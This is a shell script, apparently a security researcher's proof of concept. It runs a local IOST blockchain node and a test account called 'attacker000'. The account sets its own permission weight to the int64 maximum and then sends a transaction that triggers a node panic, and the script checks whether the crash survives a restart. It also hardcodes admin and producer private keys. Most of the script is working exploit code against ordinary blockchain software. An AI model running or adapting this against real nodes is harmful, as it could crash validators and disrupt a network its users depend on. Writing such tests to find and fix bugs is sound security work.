#!/usr/bin/env bash
# zzau3: F20 ceiling checks (cross-account write denied, blast radius, persistence after restart)
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwAU3 --expiration 90)
rm -rf /tmp/iwAU3; mkdir -p /tmp/iwAU3
PIDF=/tmp/nodeAU3.pid
sep() { echo; echo "===== $* ====="; }
pid() { cat "$PIDF" 2>/dev/null; }
head_blk() { curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | python3 -c "import sys,json;print(json.load(sys.stdin).get('head_block'))" 2>/dev/null; }
alive() { kill -0 "$(pid)" 2>/dev/null && echo yes || echo no; }

cat > /tmp/au3.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageAU3
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pAU3
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsAU3
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageAU3 p2pAU3 logsAU3; mkdir -p storageAU3 p2pAU3 logsAU3

startnode() {
  (./bin/iserver -f /tmp/au3.yml >> nodeAU3.log 2>&1 & echo $! > "$PIDF")
  for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
  sleep 6
}

startnode
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 200 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 200000 --account admin 2>&1 | tail -1
sleep 3

sep "create ordinary user account attacker000"
timeout 120 "${IW[@]}" account create attacker000 --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -2
sleep 3
echo "alive=$(alive) head=$(head_blk)"

sep "CEILING1: attacker000 tries assignPermission on other account (admin) -> expect auth error"
OUT=$("${IW[@]}" call auth.iost assignPermission '["admin","active","zzx",100]' --account attacker000 --signers "attacker000@owner" --gas_limit 4000000 2>&1); echo "$OUT" | tail -5
sleep 3
echo "alive=$(alive) head=$(head_blk)"

sep "POISON: attacker000 assignPermission own weight 9223372036854775807"
OUT=$("${IW[@]}" call auth.iost assignPermission '["attacker000","active","zzv1",9223372036854775807]' --account attacker000 --signers "attacker000@owner" --gas_limit 4000000 2>&1); echo "$OUT" | tail -5
sleep 4
echo "alive=$(alive) head=$(head_blk)"

sep "CEILING2: tx from a DIFFERENT account (admin) while attacker000 poisoned -> expect node alive"
OUT=$("${IW[@]}" call token.iost transfer '["iost","admin","attacker000","1",""]' --account admin --gas_limit 4000000 2>&1); echo "$OUT" | tail -5
sleep 4
echo "alive=$(alive) head=$(head_blk)"

sep "TRIGGER: attacker000 tx -> ReadAuth panic"
OUT=$("${IW[@]}" call token.iost transfer '["iost","attacker000","admin","1",""]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -5
sleep 4
echo "alive=$(alive) head=$(head_blk)"

sep "RESTART node with same storage, then admin tx and attacker tx again"
startnode
echo "after restart: alive=$(alive) head=$(head_blk)"
OUT=$("${IW[@]}" call token.iost transfer '["iost","admin","attacker000","1",""]' --account admin --gas_limit 4000000 2>&1); echo "$OUT" | tail -4
sleep 4
echo "after admin tx: alive=$(alive) head=$(head_blk)"
OUT=$("${IW[@]}" call token.iost transfer '["iost","attacker000","admin","1",""]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -4
sleep 4
echo "after attacker tx: alive=$(alive) head=$(head_blk)"

sep "FINAL alive=$(alive) head=$(head_blk)"
echo "--- node log panic lines ---"; grep -a "panic\|cannot unmarshal" nodeAU3.log | tail -5 | cut -c1-250
kill "$(pid)" 2>/dev/null || true
echo "===== ZZAU3 DONE ====="
